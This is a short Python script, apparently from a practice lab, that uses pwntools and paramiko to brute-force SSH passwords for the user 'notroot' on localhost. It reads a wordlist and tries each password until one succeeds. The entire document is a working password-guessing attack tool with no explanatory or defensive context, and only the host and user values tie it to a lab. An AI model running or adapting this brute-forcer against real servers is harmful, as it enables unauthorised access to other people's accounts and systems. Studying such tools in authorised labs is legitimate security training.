from pwn import *
import paramiko

host = "127.0.0.1"
username = "notroot"
attempts = 0

with open("sshloginpasswords.txt", "r") as password_list:
    for password in password_list:
        password = password.strip("\n")
        attempts += 1
        try:
            print("[{}] Attempting password: '{}'".format(attempts, password))
            response = ssh(host=host, user=username, password=password, timeout=1)
            print("[>] Valid password found: '{}'".format(password))
            response.close()
            break
        except paramiko.ssh_exception.AuthenticationException:
            print("[X] Invalid password!")
        except Exception as e:
            print("[!] Connection error: {}".format(e))
            break
